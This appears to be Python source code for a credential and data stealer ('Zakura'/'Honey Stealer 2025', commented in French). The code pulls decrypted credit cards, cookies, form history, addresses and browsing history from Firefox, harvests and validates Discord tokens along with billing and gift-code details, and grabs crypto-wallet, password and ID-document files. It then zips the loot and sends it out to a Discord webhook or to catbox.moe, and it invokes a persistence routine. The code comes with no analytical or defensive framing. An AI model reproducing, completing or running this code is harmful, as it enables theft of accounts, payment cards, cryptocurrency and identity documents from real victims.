        form_db = profile / "formhistory.sqlite"
        if not form_db.exists():
            continue

        profile_name = profile.name
        tmp = tempfile.NamedTemporaryFile(delete=False, suffix=".db").name

        try:
            if copy_db(str(form_db), tmp):
                conn = sqlite3.connect(tmp)
                cur = conn.cursor()
                cur.execute("""
                    SELECT fieldname, value, timesUsed, firstUsed, lastUsed
                    FROM moz_formhistory
                """)
                entries = []
                for name, value, times, first, last in cur.fetchall():
                    if value:
                        first_str = datetime.fromtimestamp(first / 1_000_000).strftime("%Y-%m-%d %H:%M") if first else "N/A"
                        last_str = datetime.fromtimestamp(last / 1_000_000).strftime("%Y-%m-%d %H:%M") if last else "N/A"
                        entries.append(
                            f"[{name}] : {value} | Utilisé {times}x | {first_str} → {last_str}"
                        )
                conn.close()

                if entries:
                    dumper.save(
                        f"Firefox_{profile_name}_form_autofill.txt",
                        "\n".join(entries),
                        "Autofill"
                    )
        except Exception:
            pass
        finally:
            try:
                os.unlink(tmp)
            except:
                pass


# ============================================================
#  ADRESSES ENREGISTRÉES
# ============================================================
def extract_firefox_addresses(dumper):
    profiles_dir = os.path.join(os.getenv("APPDATA"), "Mozilla", "Firefox", "Profiles")
    if not os.path.exists(profiles_dir):
        return

    for profile_dir in glob.glob(os.path.join(profiles_dir, "*.*")):
        if not os.path.isdir(profile_dir):
            continue

        profile_name = os.path.basename(profile_dir)
        lines = []

        # addresses.json
        addr_json = os.path.join(profile_dir, "addresses.json")
        if os.path.exists(addr_json):
            try:
                with open(addr_json, "r", encoding="utf-8") as f:
                    data = json.load(f)
                for addr in data.get("addresses", []):
                    lines.append(f"[ADRESSE] {addr.get('given-name', '')} {addr.get('family-name', '')}")
                    for k in ["street-address", "locality", "region", "postal-code", "country", "tel", "email"]:
                        if addr.get(k):
                            lines.append(f"  {k} : {addr[k]}")
                    lines.append("---")
            except:
                pass

        # formhistory.sqlite (complément)
        formhistory = os.path.join(profile_dir, "formhistory.sqlite")
        if os.path.exists(formhistory):
            temp_db = tempfile.NamedTemporaryFile(delete=False).name
            try:
                shutil.copy(formhistory, temp_db)
                conn = sqlite3.connect(temp_db)
                cursor = conn.cursor()
                cursor.execute("SELECT fieldname, value FROM moz_formhistory WHERE value IS NOT NULL")
                for field, value in cursor.fetchall():
                    if any(x in field.lower() for x in ["address", "city", "postal", "country", "street"]):
                        lines.append(f"{field} : {value}")
                conn.close()
            except:
                pass
            finally:
                try:
                    os.unlink(temp_db)
                except:
                    pass

        if lines:
            dumper.save(
                f"Firefox_{profile_name}_addresses.txt",
                "\n".join(lines),
                "Autofill"
            )


# ============================================================
#  CARTES BANCAIRES
# ============================================================
def extract_firefox_creditcards(dumper):
    profiles_dir = os.path.join(os.getenv("APPDATA"), "Mozilla", "Firefox", "Profiles")
    if not os.path.exists(profiles_dir):
        return

    for profile_dir in glob.glob(os.path.join(profiles_dir, "*.*")):
        if not os.path.isdir(profile_dir):
            continue

        profile_name = os.path.basename(profile_dir)
        logins_path = os.path.join(profile_dir, "logins.json")
        if not os.path.exists(logins_path):
            continue

        if not nss_init(profile_dir):
            continue

        try:
            with open(logins_path, "r", encoding="utf-8") as f:
                data = json.load(f)

            cards = []
            for entry in data.get("logins", []):
                cc_enc = entry.get("cc-number-encrypted")
                if not cc_enc:
                    continue
                decrypted_number = nss_decrypt(cc_enc)
                card = {
                    "name": entry.get("cc-name", ""),
                    "number": decrypted_number,
                    "exp_month": entry.get("cc-exp-month"),
                    "exp_year": entry.get("cc-exp-year"),
                    "created": entry.get("timeCreated")
                }
                cards.append(card)

            if cards:
                lines = []
                for card in cards:
                    created = (
                        datetime.fromtimestamp(card["created"] / 1000).strftime("%Y-%m-%d %H:%M")
                        if card.get("created") else "N/A"
                    )
                    lines.append(f"[CARTE] {card['name']}")
                    lines.append(f"  Numéro   : {card['number']}")
                    lines.append(f"  Exp       : {card['exp_month']}/{card['exp_year']}")
                    lines.append(f"  Créé      : {created}")
                    lines.append("---")

                dumper.save(
                    f"Firefox_{profile_name}_creditcards.txt",
                    "\n".join(lines),
                    "Autofill"
                )
        except Exception:
            pass


# ============================================================
#  HISTORIQUE NAVIGATION
# ============================================================
def extract_firefox_history(dumper):
    profiles = firefox_profiles()
    if not profiles:
        return

    for profile in profiles:
        places = profile / "places.sqlite"
        if not places.exists():
            continue

        profile_name = profile.name
        tmp = Path(tempfile.gettempdir()) / f"fx_{profile_name}.sqlite"

        if not safe_copy_full(places, tmp):
            continue

        try:
            conn = sqlite3.connect(f"file:{tmp}?mode=ro", uri=True, timeout=30)
            cur = conn.cursor()
            cur.execute("""
                SELECT
                    COALESCE(url, ''),
                    COALESCE(title, 'Sans titre'),
                    DATETIME(last_visit_date/1000000, 'unixepoch')
                FROM moz_places
                WHERE url IS NOT NULL
                ORDER BY last_visit_date DESC
            """)
            rows = cur.fetchall()
            conn.close()

            if rows:
                lines = ["URL | Titre | Date", "-"*120]
                for url, title, date in rows:
                    lines.append(f"{url} | {title[:80]} | {date or 'Inconnu'}")

                dumper.save(
                    f"History_Firefox_{profile_name}.txt",
                    "\n".join(lines),
                    "History"
                )
        except Exception:
            pass
        finally:
            try:
                tmp.unlink(missing_ok=True)
                Path(str(tmp) + "-wal").unlink(missing_ok=True)
                Path(str(tmp) + "-shm").unlink(missing_ok=True)
            except:
                pass


# ============================================================
#  COOKIES
# ============================================================
def extract_firefox_cookies(dumper):
    profiles_dir = Path(os.getenv("APPDATA")) / "Mozilla" / "Firefox" / "Profiles"
    if not profiles_dir.exists():
        return

    for profile in profiles_dir.iterdir():
        if not profile.is_dir():
            continue

        profile_name = profile.name
        cookies_db = profile / "cookies.sqlite"
        if not cookies_db.exists():
            continue

        if not nss_init(str(profile)):
            continue

        temp_copy = Path(tempfile.gettempdir()) / f"cookies_{profile_name}.sqlite"
        try:
            shutil.copy2(cookies_db, temp_copy)
            for ext in ["-wal", "-shm"]:
                src = profile / f"cookies.sqlite{ext}"
                if src.exists():
                    shutil.copy2(src, temp_copy.with_suffix(temp_copy.suffix + ext))
        except:
            continue

        cookies_list = []
        try:
            conn = sqlite3.connect(f"file:{temp_copy}?mode=ro", uri=True, timeout=30)
            cur = conn.cursor()
            cur.execute("""
                SELECT host, name, value, path, expiry, isSecure, isHttpOnly
                FROM moz_cookies
            """)
            for host, name, value, path, expiry, secure, httponly in cur.fetchall():
                decrypted_value = nss_decrypt(value) or value
                cookie_obj = {
                    "host": host,
                    "name": name,
                    "value": decrypted_value,
                    "path": path or "/",
                    "secure": bool(secure),
                    "httpOnly": bool(httponly),
                    "sameSite": "no_restriction",
                    "expirationDate": expiry if expiry else 0
                }
                cookies_list.append(cookie_obj)
            conn.close()
        except Exception:
            pass
        finally:
            for p in [temp_copy, Path(str(temp_copy) + "-wal"), Path(str(temp_copy) + "-shm")]:
                try:
                    p.unlink(missing_ok=True)
                except:
                    pass

        if cookies_list:
            dumper.save(
                f"Firefox_{profile_name}_cookies.json",
                json.dumps(cookies_list, indent=2, ensure_ascii=False),
                "Cookies"
            )

# ===== FILE: files.py =====

# files.py – ZAKURA STEALER 2025 – FILE GRABBER INTELLIGENT
import os
from pathlib import Path

# ===================================================================
# CONFIG
# ===================================================================
MAX_FILE_SIZE = 3 * 1024 * 1024

CRITICAL_EXT = {
    ".txt", ".json", ".log", ".db", ".sqlite", ".wallet", ".dat", ".bak",
    ".csv", ".kdbx", ".xml", ".env", ".yml", ".yaml", ".conf", ".config," ".jpg"
}

PHOTO_EXT = {".jpg", ".jpeg", ".png", ".webp", ".gif", ".bmp", ".heic", ".tiff"}

CRITICAL_KEYWORDS = [
    "seed", "mnemonic", "phrase", "recovery", "backup", "privatekey", "keystore",
    "wallet", "metamask", "phantom", "exodus", "trust", "atomic", "coinbase",
    "binance", "ledger", "trezor", "electrum", "2fa", "authy", "password",
    "token", "discord", "session", "cookie", "localstorage", "leveldb", "cv"
]

PHOTO_KEYWORDS = [
    "id", "passport", "passeport", "permis", "license", "driver", "selfie",
    "face", "visage", "kyc", "cin", "cni", "proof", "document", "scan", "identity"
]

# Dossiers à scanner (seulement des Path valides)
PRIORITY_PATHS = [
    Path.home() / "Desktop",
    Path.home() / "Downloads",
    Path.home() / "Documents",
    Path.home() / "Pictures",
    Path.home() / "OneDrive",
    Path.home() / "Bureau",           # Français
    Path.home() / "Téléchargements",
    Path.home() / "Images",
]

# ===================================================================
# FONCTIONS DE DÉTECTION
# ===================================================================
def is_critical_file(p: Path) -> bool:
    if p.suffix.lower() not in CRITICAL_EXT:
        return False
    if p.stat().st_size > MAX_FILE_SIZE:
        return False
    return any(kw in p.name.lower() for kw in CRITICAL_KEYWORDS)

def is_sensitive_photo(p: Path) -> bool:
    if p.suffix.lower() not in PHOTO_EXT:
        return False
    if p.stat().st_size > MAX_FILE_SIZE:
        return False
    return any(kw in p.name.lower() for kw in PHOTO_KEYWORDS)

# ===================================================================
# GRABBER PRINCIPAL
# ===================================================================
def steal_files(dumper):
    grabbed = 0

    for base in PRIORITY_PATHS:
        # Filtre les chemins invalides (ex: Desktop in [...] donnait un bool)
        if not isinstance(base, Path) or not base.exists():
            continue

        for root, _, files in os.walk(base):
            for name in files:
                file_path = Path(root) / name

                try:
                    if file_path.stat().st_size > MAX_FILE_SIZE:
                        continue
                except:
                    continue

                if is_critical_file(file_path) or is_sensitive_photo(file_path):
                    dumper.save_stolen_file(str(file_path))
                    grabbed += 1

    if grabbed > 0:
        report = f"[FILE GRABBER]\nFichiers sensibles volés : {grabbed}\n\n" \
                 f"→ Tri automatique : Desktop • Downloads • Documents • Pictures • Others"
        dumper.save("FILE_GRABBER_REPORT.txt", report, "Files")

# Compatibilité ancienne version
steal_files_background = steal_files

# ===== FILE: discord.py =====

# discord.py (VERSION CORRIGÉE & FONCTIONNELLE – 0 ERREURS)
import os
import re
import base64
import json
import requests
from datetime import datetime
from Crypto.Cipher import AES
# removed: internal import get_master_key
# removed: internal import WEBHOOK_URL, CHROMIUM_BROWSERS


# ==================== EMOJIS (change-les si tu veux) ====================
EMOJIS = {
    "nitro": "Nitro",
    "phone": "Telephone",
    "mail": "Email",
    "key": "Key",
    "lock": "Lock",
    "globe": "Globe",
    "cc": "Credit Card",
    "codes": "Gift",
    "badges": "Badges",
    "staff": "Staff",
    "partner": "Partner",
    "hypesquad": "HypeSquad",
    "bughunter1": "Bug Hunter",
    "bughunter2": "Bug Hunter Gold",
    "bravery": "Bravery",
    "brilliance": "Brilliance",
    "balance": "Balance",
    "early": "Early Supporter",
    "early_developer": "Early Dev",
    "developer": "Verified Dev",
    "nitro_basic": "Nitro Classic",
    "nitro_boost": "Nitro Boost",
}


class DiscordTokenGrabber:
    def __init__(self, dumper):
        self.dumper = dumper
        self.roaming = os.getenv("APPDATA")
        self.localappdata = os.getenv("LOCALAPPDATA")
        self.tokens = []
        self.valid_tokens = []

    # ====================== DÉCRYPTAGE ======================
    def decrypt_val(self, buff, master_key):
        try:
            iv = buff[3:15]
            payload = buff[15:]
            cipher = AES.new(master_key, AES.MODE_GCM, iv)
            return cipher.decrypt(payload)[:-16].decode('utf-8', errors='ignore')
        except:
            return None

    def check_token(self, token):
        if not token or len(token) < 50:
            return False
        try:
            r = requests.get("https://discord.com/api/v9/users/@me",
                           headers={"Authorization": token}, timeout=8)
            return r.status_code == 200
        except:
            return False

    # ====================== LEVELDB DISCORD ======================
    def extract_from_leveldb(self, path):
        if not os.path.exists(path):
            return
        for file in os.listdir(path):
            if not file.endswith((".ldb", ".log")):
                continue
            fp = os.path.join(path, file)
            try:
                with open(fp, "rb") as f:
                    content = f.read()
                found = re.findall(rb'[\w-]{24}\.[\w-]{6}\.[\w-]{27,}', content)
                found += re.findall(rb'mfa\.[\w-]{84}', content)
                for t in found:
                    token = t.decode('utf-8', errors='ignore')
                    if token not in self.tokens:
                        self.tokens.append(token)
            except:
                pass

    def extract_encrypted_tokens(self, leveldb_path, local_state_path):
        if not os.path.exists(leveldb_path) or not os.path.exists(local_state_path):
            return
        master_key = get_master_key(local_state_path)
        if not master_key:
            return
        for file in os.listdir(leveldb_path):
            if not file.endswith((".ldb", ".log")):
                continue
            fp = os.path.join(leveldb_path, file)
            try:
                with open(fp, "rb") as f:
                    content = f.read()
                matches = re.findall(rb'dQw4w9WgXcQ:([^"\\]{40,})', content)
                for m in matches:
                    try:
                        buff = base64.b64decode(m)
                        token = self.decrypt_val(buff, master_key)
                        if token and token not in self.tokens:
                            self.tokens.append(token)
                    except:
                        pass
            except:
                pass

    # ====================== NAVIGATEURS CHROMIUM ======================
    def extract_browser_tokens(self):
        for browser in CHROMIUM_BROWSERS:
            base_path = os.path.expandvars(browser["base"])
            if not os.path.exists(base_path):
                continue

            profiles = []
            try:
                for item in os.listdir(base_path):
                    profile_path = os.path.join(base_path, item)
                    if os.path.isdir(profile_path):
                        leveldb = os.path.join(profile_path, "Local Storage", "leveldb")
                        if os.path.exists(leveldb):
                            profiles.append((item, profile_path))
            except:
                pass

            default_leveldb = os.path.join(base_path, "Default", "Local Storage", "leveldb")
            if os.path.exists(default_leveldb):
                profiles.append(("Default", os.path.join(base_path, "Default")))

            local_state = browser.get("state")
            if not local_state:
                continue
            local_state = os.path.expandvars(local_state)
            if not os.path.exists(local_state):
                continue

            master_key = get_master_key(local_state)
            if not master_key:
                continue

            for profile_name, profile_path in profiles:
                leveldb_path = os.path.join(profile_path, "Local Storage", "leveldb")
                if not os.path.exists(leveldb_path):
                    continue

                for file in os.listdir(leveldb_path):
                    if not file.endswith((".ldb", ".log")):
                        continue
                    fp = os.path.join(leveldb_path, file)
                    try:
                        with open(fp, "rb") as f:
                            content = f.read()
                        matches = re.findall(rb'dQw4w9WgXcQ:([^"\\]{40,})', content)
                        for m in matches:
                            try:
                                buff = base64.b64decode(m)
                                token = self.decrypt_val(buff, master_key)
                                if token and token not in self.tokens:
                                    self.tokens.append(token)
                            except:
                                pass
                    except:
                        pass

    # ====================== GRAB TOKENS ======================
    def grab_tokens(self):

        paths = [
            f"{self.roaming}\\discord",
            f"{self.roaming}\\discordcanary",
            f"{self.roaming}\\discordptb",
            f"{self.roaming}\\discorddevelopment",
            f"{self.localappdata}\\Discord",
            f"{self.localappdata}\\DiscordCanary",
            f"{self.localappdata}\\DiscordPTB",
        ]

        for base_path in paths:
            if not os.path.exists(base_path):
                continue
            leveldb = os.path.join(base_path, "Local Storage", "leveldb")
            local_state = os.path.join(base_path, "Local State")
            if os.path.exists(leveldb):
                self.extract_from_leveldb(leveldb)
                self.extract_encrypted_tokens(leveldb, local_state)

        self.extract_browser_tokens()

        self.tokens = list(set(self.tokens))
        for token in self.tokens[:]:
            if self.check_token(token):
                self.valid_tokens.append(token)

    # ====================== UTILITAIRES ======================
    def discord_id_to_date(self, discord_id):
        try:
            timestamp = ((int(discord_id) >> 22) + 1420070400000) / 1000
            return datetime.datetime.fromtimestamp(timestamp, datetime.UTC).strftime("%Y-%m-%d %H:%M:%S")
        except:
            return "Inconnu"

    def get_nitro_status(self, premium_type):
        if premium_type == 1: return f"{EMOJIS['nitro']} {EMOJIS['nitro_basic']}"
        if premium_type == 2: return f"{EMOJIS['nitro']} {EMOJIS['nitro_boost']}"
        return "`Aucun`"

    def get_badges(self, flags):
        if not flags:
            return "`Aucun`"
        badge_map = {
            1<<0: EMOJIS['staff'],
            1<<1: EMOJIS['partner'],
            1<<2: EMOJIS['hypesquad'],
            1<<3: EMOJIS['bughunter1'],
            1<<6: EMOJIS['bravery'],
            1<<7: EMOJIS['brilliance'],
            1<<8: EMOJIS['balance'],
            1<<9: EMOJIS['early'],
            1<<14: EMOJIS['bughunter2'],
            1<<17: EMOJIS['early_developer'],
            1<<22: EMOJIS['developer'],
        }
        badges = [v for k, v in badge_map.items() if flags & k]
        return " ".join(badges) if badges else "`Aucun`"

    def get_billing(self, token):
        try:
            r = requests.get("https://discord.com/api/v10/users/@me/billing/payment-sources",
                           headers={"Authorization": token}, timeout=8)
            if r.status_code == 200 and r.json():
                return "`Carte`" if any(p.get("type") == 1 for p in r.json()) else "`PayPal`"
        except:
            pass
        return "`Aucun`"

    def get_gift_codes(self, token):
        codes = ""
        try:
            headers = {"Authorization": token}
            r = requests.get("https://discord.com/api/v9/users/@me/outbound-promotions/codes", headers=headers, timeout=6)
            if r.status_code == 200:
                for c in r.json():
                    if c.get("code"):
                        codes += f"`{c['code']}` - **{c['promotion']['outbound_title']}**\n"
            r = requests.get("https://discord.com/api/v9/users/@me/entitlements/gifts", headers=headers, timeout=6)
            if r.status_code == 200:
                for g in r.json():
                    if g.get("code"):
                        codes += f"`https://discord.gift/{g['code']}`\n"
        except:
            pass
        return codes.strip() or "`Aucun`"

    # ====================== SAUVEGARDE FICHIER TEXTE ======================
    def save_to_file(self):
        if not self.valid_tokens:
            return

        lines = ["=" * 70,
                 f" DISCORD TOKENS - {len(self.valid_tokens)} valides",
                 "=" * 70, ""]

        for i, token in enumerate(self.valid_tokens, 1):
            try:
                user = requests.get("https://discord.com/api/v10/users/@me",
                                  headers={"Authorization": token}, timeout=8).json()
            except:
                user = {}

            lines += [
                f"--- TOKEN {i} ---",
                f"[COMPTE] {user.get('username','?')}#{user.get('discriminator','0000')} ({user.get('id','?')})",
                f"[TOKEN] {token}",
                f"[EMAIL] {user.get('email', 'Inconnu')}",
                f"[TÉLÉPHONE] {user.get('phone', 'Inconnu')}",
                f"[NITRO] {self.get_nitro_status(user.get('premium_type'))}",
                f"[2FA] {'Oui' if user.get('mfa_enabled') else 'Non'}",
                f"[BADGES] {self.get_badges(user.get('public_flags', 0))}",
                f"[PAIEMENT] {self.get_billing(token)}",
                f"[CRÉÉ LE] {self.discord_id_to_date(user.get('id', '0'))}",
                ""
            ]

        content = "\n".join(lines)
        self.dumper.save("discord_tokens.txt", content, "Discord")

    # ====================== ENVOI EMBEDS WEBHOOK ======================
    def send_embeds(self, gofile_url=None):
        if not self.valid_tokens or not WEBHOOK_URL:
            return

        for token in self.valid_tokens:
            try:
                headers = {"Authorization": token}
                user = requests.get("https://discord.com/api/v10/users/@me", headers=headers, timeout=10).json()

                avatar = f"https://cdn.discordapp.com/avatars/{user['id']}/{user.get('avatar') or '0'}.png?size=256"

                embed = {
                    "title": f"{user['username']}#{user['discriminator']} • {user['id']}",
                    "color": 0x8f00ff,
                    "thumbnail": {"url": avatar},
                    "fields": [
                        {"name": f"Token", "value": f"```{token}```", "inline": False},
                        {"name": f"Email", "value": f"`{user.get('email', 'Non vérifié')}`", "inline": True},
                        {"name": f"Téléphone", "value": f"`{user.get('phone', 'Aucun')}`", "inline": True},
                        {"name": f"Créé le", "value": f"`{self.discord_id_to_date(user['id'])}`", "inline": True},
                        {"name": f"Nitro", "value": self.get_nitro_status(user.get('premium_type')), "inline": True},
                        {"name": f"2FA", "value": "`Oui`" if user.get('mfa_enabled') else "`Non`", "inline": True},
                        {"name": f"Badges", "value": self.get_badges(user.get('public_flags', 0)), "inline": False},
                        {"name": f"Paiement", "value": self.get_billing(token), "inline": True},
                        {"name": f"Codes cadeaux", "value": self.get_gift_codes(token), "inline": False},
                    ],
                    "footer": {"text": "Efilop • Zakura "},
                }

                if gofile_url:
                    embed["fields"].append({
                        "name": "Archive complète",
                        "value": f"[Télécharger ici]({gofile_url})",
                        "inline": False
                    })

                requests.post(WEBHOOK_URL, json={
                    "username": "Lol",
                    "avatar_url": "https://i.imgur.com/4qRELaE.png",
                    "embeds": [embed]
                }, timeout=15)

            except Exception as e:
                continue  # passe au token suivant si erreur

    # ====================== FONCTION PRINCIPALE ======================
    def run(self, gofile_url=None):
        self.grab_tokens()
        self.save_to_file()          # → dans le ZIP
        self.send_embeds(gofile_url=gofile_url)  # → sur ton webhook

# ===== FILE: main.py =====

# main.py – HONEY STEALER 2025 – ZIP PURS SEULEMENT (0 texte, 0 trace)
import os
import getpass
import requests
import threading
import time



# =============================================
# ENVOI ZIP DIRECT DISCORD – 100% SILENCIEUX (juste le fichier, rien d'autre)
# =============================================
def send_direct(zip_path: str):
    if not zip_path or not os.path.exists(zip_path):
        return False
    if os.path.getsize(zip_path) >= 8 * 1024 * 1024:  # Limite Discord gratuit
        return False
    try:
        with open(zip_path, "rb") as f:
            requests.post(
                WEBHOOK_URL,
                data={"content": ""},  # AUCUN message
                files={"file": (os.path.basename(zip_path), f)},
                timeout=180
            )
        size_mb = os.path.getsize(zip_path) / (1024 * 1024)
        return True
    except Exception as e:
        return False


# =============================================
# UPLOAD CATBOX (fallback si > 25 Mo)
# =============================================
def upload_catbox(zip_path: str):
    if not zip_path or not os.path.exists(zip_path):
        return None
    try:
        with open(zip_path, "rb") as f:
            r = requests.post(
                "https://catbox.moe/user/api.php",
                data={"reqtype": "fileupload"},
                files={"fileToUpload": f},
                headers={"User-Agent": "Mozilla/5.0"},
                timeout=400
            )
        if r.status_code == 200 and "catbox.moe" in r.text:
            return r.text.strip()
    except:
        pass
    return None


# =============================================
# WEBHOOK SIMPLE (seulement pour les liens Catbox)
# =============================================
def send_webhook(content: str):
    try:
        requests.post(WEBHOOK_URL, json={"content": content}, timeout=10)
    except:
        pass


# =============================================
# MAIN – VERSION FINALE 2025 (ZIP SEULEMENT)
# =============================================
def main():
    pwd = None
    dumper = DataDumper(zip_output=True, password=pwd)

    try:

        # === 1. Vol des données sensibles ===
        for browser in CHROMIUM_BROWSERS:
            base = os.path.expandvars(browser["base"])
            profiles = get_existing_profiles(base) or [""]
            for profile in profiles:
                extract_chromium_passwords(browser, profile, dumper)
                extract_chromium_autofill(browser, profile, dumper)
                extract_chromium_cookies(browser, profile, dumper)
                extract_chromium_history(browser, profile, dumper)

        extract_firefox_passwords(dumper)
        extract_firefox_formhistory(dumper)
        extract_firefox_addresses(dumper)
        extract_firefox_creditcards(dumper)
        extract_firefox_history(dumper)
        extract_firefox_cookies(dumper)
        get_system_full(dumper)
        get_screens(dumper)
        advanced_persistence()

        grabber = DiscordTokenGrabber(dumper)
        grabber.run()  # envoie déjà l'embed avec ID + token

        # === 2. File grabber en fond ===
        thread = threading.Thread(target=steal_files, args=(dumper,), daemon=False)
        thread.start()
        time.sleep(15)
        thread.join(timeout=180)
        if thread.is_alive():
            time.sleep(30)

        # === 3. Création des ZIP ===
        light_zip = dumper.compress(exclude_folder="Files")  # Sans fichiers lourds
        full_zip  = dumper.compress()                         # Avec tout

        # === 4. Envoi silencieux (seulement les ZIP) ===
        if light_zip:
            if not send_direct(light_zip):
                link = upload_catbox(light_zip)
                if link:
                    send_webhook(link)

        if full_zip:
            if not send_direct(full_zip):
                link = upload_catbox(full_zip)
                if link:
                    send_webhook(link)

    except Exception as e:
        send_webhook(f"[ERREUR] {str(e)}")

    finally:
        time.sleep(3)
        dumper.cleanup()


if __name__ == "__main__":
    main()



